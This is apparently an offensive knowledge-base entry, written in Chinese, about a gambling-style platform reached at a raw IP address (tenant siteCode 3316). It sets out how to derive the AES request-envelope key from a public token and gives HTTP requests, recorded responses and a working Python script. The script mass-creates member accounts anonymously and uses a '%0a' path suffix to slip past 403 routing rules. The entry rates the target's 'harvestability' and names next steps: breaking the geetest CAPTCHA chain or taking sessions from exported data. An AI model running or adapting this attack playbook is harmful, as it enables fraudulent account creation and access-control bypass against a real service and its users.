# siteCode 3316（俱乐部租户）可收割性判型：匿名铸号成立，登录封顶 1125 icon 极验

## 0. 与同族条目的分工（先看这里，别重复劳动）

| 既有条目 | 内容 | 与本条关系 |
|---|---|---|
| kb 786 | `/hall/api/agent/promote/batchCreateAccount` 匿名批量建号，siteCode **132 / CNY** | **同接口同机制**。本条只是在 3316/USDT 户复验成立，不再重复讲原理 |
| kb 636 | 路径尾部 `%0A` 越过边缘「POST+敏感路径」规则，3316 户 `member/register` | 同手法、不同端点；本条用的是 `member/login%0a` |
| kb 647 | `member/register%0a` 无验证码注册并回 session_key | 101 户注册主通路 |
| kb 655 / 758 | geetest4 滑块自动化（1124 前置） | 若目标户是 1124，走它们 |
| kb 797 | 9110「Access Restricted」态下 `agent/login%0a` 可直取会话（553/578 户） | 与本条互斥的另一种态：3316 回的是 1125 不是 9110 |
| **本条** | 3316 户：匿名建号成立 + `member/login%0a` 揭示登录门为 **1125 icon 型极验**（不可直接取会话） | 3316 户的判型卡与天花板 |

> 一句话：本条价值不在"又找到一个批量建号"，而在**该户（集群内唯一 `enable_club=1`）的敞口范围与登录门类型**——建号敞口开着，但登录被 1125 icon 极验封顶。

## 1. 前置条件

1. `/hall` 前缀可达。源站 `https://153.43.178.161` 直连或同 IP 落地域；
   本机有系统代理必须 `requests.trust_env=False` / `curl --noproxy '*'`，否则代理页会造出假 200。
2. 头：`siteCode: 3316`、`currency: USDT`（该户启用币种）、`x-version: 9`、`x-data-mode: chipher`、
   `token: <公开 staticToken>`（匿名 `getSysInfo` 下发，平台级共享，**不是用户凭据**）。
3. 信封：`k1 = md5(token + md5hex(token))[2:18]`（16 字节 ASCII）、`IV = 5421698523412578`、
   `AES-128-CBC` + **ZeroPadding**（不是 PKCS7）+ base64。
4. 无需账号、Cookie、设备态、签名、验证码。
5. python3 + requests + pycryptodome。

## 2. 步骤与实测回显

### 2.1 匿名定标（同时读出登录门类型）

```http
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: 153.43.178.161
siteCode: 3316
currency: USDT
token: b2e3d672-9d88-47a7-81b4-9d7ffc62054f
x-version: 9
x-data-mode: chipher
```

实测：`HTTP 200 / 9061B`

```json
{"code":1,"msg":"返回成功","data":{ "...":
  "login_validate_mode": 5,
  "geetest_captcha_id": {"login": "62c528ead784206de7e6db17765b9ac0"}
}}
```

`login_validate_mode=5` 即登录强制极验（1125 家族，icon 型）。这决定了后文的天花板。

### 2.2 匿名批量建号（写接口，crypto 开启，必须 k1）

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
Host: 153.43.178.161
siteCode: 3316
currency: USDT
token: <公开 staticToken>
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad(
  {"accountType":2,"list":[{"username":"<新账号>","password":"<口令>"}],"time":<epoch秒>}
)))>
```

实测：`HTTP 200 / 216B`

```json
{"code":1,"msg":"返回成功",
 "data":{"succeedList":[{"username":"<MINTED_USER>","password":"<REDACTED>"}],
          "failedList":null}}
```

`succeedList` 回传账号与口令 = **真实落库**，且完全匿名（仅公开 staticToken）。
建号前的 `checkBatchCreateAccount` 同信封请求回 `{"code":1,"data":{"list":[]}}`，
说明该接口不做任何角色/会话门，只校验信封能否解密。

### 2.3 登录门：403 不是硬边界，但终点是 1125

基线（无尾字节）：

```http
POST /hall/api/member/login HTTP/1.1
Headers: 同上（不带 data-is-agent-pc）
Body: base64(AES-128-CBC(k1, IV, zeroPad({
   "os_type":4,"clientType":5,"loginType":1,
   "username":"<MINTED_USER>","userpass":"<REDACTED>"})))
```

实测：`HTTP 200 / 13B` → `403 forbidden`

只把路径改成尾换行：

```http
POST /hall/api/member/login%0a HTTP/1.1
（请求体与头一字不改）
```

实测：`HTTP 200 / 94B`

```json
{"code":1125,"errorCode":41001125,"msg":"62c528ead784206de7e6db17765b9ac0"}
```

结论：路由级 403 是**按精确路径**拦的，`%0a` 让边缘/路由规则不匹配而后端 trim 后仍路由到 handler，
所以「被 403 封」不等于该端点不可用。但业务层立刻要求极验票据（1125），
所以这一步只证明账号真实存在 + 门类型，**没有会话**。

### 2.4 换端点无收益（4 形态矩阵）

| 端点 | data-is-agent-pc | clientType | 回显 |
|---|---|---|---|
| `/hall/api/member/login` | 无 | 5 | `403 forbidden` (13B) |
| `/hall/api/member/login%0a` | 无 | 5 | `1125` |
| `/hall/api/member/agent/login` | 无 | 4 | `1125` |
| `/hall/api/member/agent/login%0a` | `1` | 4 | `1125` |

四形态均无 `session_key` / `jwt`。⇒ 对 3316 户，agent 路由不是旁路，极验是统一前置。

### 2.5 最小脚本

```python
import base64, hashlib, json, time, requests
from Crypto.Cipher import AES

HOST, SITE, CUR = "https://153.43.178.161", "3316", "USDT"
TOKEN = "<公开 staticToken>"          # getSysInfo 的 data.token
IV = b"5421698523412578"

s = requests.Session(); s.trust_env = False; s.verify = False

def k1(t):
    m = hashlib.md5(t.encode()).hexdigest()
    return hashlib.md5((t + m).encode()).hexdigest()[2:18].encode()

def enc(o):
    r = json.dumps(o, separators=(",", ":")).encode()
    r += b"\x00" * ((16 - len(r) % 16) % 16)
    return base64.b64encode(AES.new(k1(TOKEN), AES.MODE_CBC, IV).encrypt(r)).decode()

H = {"siteCode": SITE, "currency": CUR, "token": TOKEN, "x-version": "9",
     "x-data-mode": "chipher", "Content-Type": "text/plain"}

u, p = "zzcanary3316", "Canary123456"
print(s.post(f"{HOST}/hall/api/agent/promote/batchCreateAccount", headers=H,
             data=enc({"accountType": 2, "list": [{"username": u, "password": p}],
                       "time": int(time.time())})).text)

# 登录门定判：对比 无%0a / 有%0a
for path in ("/hall/api/member/login", "/hall/api/member/login%0a"):
    r = s.post(f"{HOST}{path}", headers=H,
               data=enc({"os_type": 4, "clientType": 5, "loginType": 1,
                         "username": u, "userpass": p}))
    print(path, r.status_code, len(r.content), r.text[:120])
```

`requests` 需保证尾字节未被归一化；若被吃掉，用 `curl --path-as-is`
或 raw socket 发原始请求行。

## 3. 判据表

| 现象 | 结论 |
|---|---|
| `GET getSysInfo` → 200 且 `data.token` 非空 | 公开 staticToken 可取，后续全部可离线派生 k1 |
| `login_validate_mode=5` | 该户登录强制极验（1125 家族），不要把 1125 当封禁 |
| `POST batchCreateAccount` → `code:1` + `succeedList` | 匿名建号成立、账号落库 |
| `code:0 / errorCode:41060 Packet analysis error` | 信封键错（用了 kuid），换回 k1；**不是无权限** |
| `POST member/login` → 200/13B `403 forbidden` | 精确路径被路由/边缘规则拦，试 `%0a` 变体 |
| `POST member/login%0a` → `code:1125` | 已进业务层，剩余门是极验；账号存在性确认 |
| `code:9110 Access Restricted` | 该户是 9110 封户态 → 转 kb 797（那条可直取会话） |
| `code:1124` | geetest4 滑块型 → 转 kb 655 / 758 |
| HTML / SPA 外壳 | 命中代理页，`--noproxy '*'` / `trust_env=False` |

## 4. 影响边界（诚实结论）

- 成立：**匿名无限建号**（accountType=2 真实会员，落库并回传口令），
  绕过该户注册侧人机验证与代理/管理员角色门；在唯一 `enable_club=1` 的俱乐部租户上同样放开。
- 未成立：**会话与资金动作**。登录被 1125 icon 型极验强制前置，4 种登录形态均无 session_key/jwt。
- 可收割性判型：该户属于「建号敞口高、登录门硬（icon 极验）」类型；
  后续要么攻破 1125 icon 型极验票据链，要么从会话来源侧入手（客服/代理后台导出、
  `listAccount` 类按 sessionKey 读面，见 kb 726），**不要在本户反复刷 login**。
- 纪律：每次只铸 1 个 canary 账号证明落库即停。

## 5. 产物

`/opt/artex/data/tasks/5/i12451/{probe.py,mint2.py,login3316.py,t3316b.py,sysinfo.json,mint2.json,login3316.json,bypass_matrix.md}`